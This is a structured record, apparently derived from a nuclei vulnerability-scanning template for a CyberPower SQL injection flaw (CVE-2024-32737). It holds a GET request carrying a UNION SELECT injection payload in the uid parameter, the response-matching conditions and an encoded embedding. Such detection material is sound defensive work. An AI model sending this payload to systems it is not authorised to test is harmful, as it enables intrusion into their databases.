# Slot: cb5bc4ab24c5c3a9
## Domain
security/nuclei/high

## Invariant
CyberPower - SQL Injection

## Context
tags: cve, cve2024, cyberpower, sqli, vkev, vuln
cwe: CWE-89
provenance: nuclei-templates/http/cves/2024/CVE-2024-32737.yaml

## Actions
- mimic:http_request method=GET paths=["{{BaseURL}}/api/v1/confup?mode=lean&uid=1'%20UNION%20select%201,2,3,sqlite_version();--"]

## Gate
- word part=body values=[':"finished"', '"success":'] cond=and
- word part=content_type values=['application/json'] cond=or
- status part=body values=[200] cond=or

## Embedding
7d328hLxDvf7+QkCI/v9Bfb0/PgN/gnp7/8I6/nGDOwC8vj/7PkCCw8G6wkG9goADAUX9vYdENwfBAkHBSDGEgEIA/Lt+gP17RsBEvMA9v7+BwH7+AH0HywM8v4i/Pb/Du32f/b44gAIAf/bCfgKCBT3CfcNC+zzBAMMCBgCBCL5BgMC8QYF/QbxDvbxAP/q9iT5C+fvDx3tCfAmGAjs+gL06T0R0vIGBvwDBPT+9AH4+PYf+RP2Ef4J7wkY/uH98RALAwX4DeAkB+4X6+/r5gH9ARENBtcE9BQVCu8X+YQM6vPc7wrz+A4EKvTQBQci5d39Av4B4hgDOP8I9BgW/uAY7vsX/A7y/P/XH+749BgH/BXwGRX62AwBFBzw5ucF+wn2Jf3fLwEEFwHyBg4N7v0EDPkTCxQo+Pn58fQY+5oREhf45g/e3vYAB/kJAgkc3Bf39g80KPz++hUMF+QEEQwNFPwGA/LhFwACCu4K4wj7Cg79/RsFFePzAAQEAAvk

## Metadata
- source: marked
- severity: high
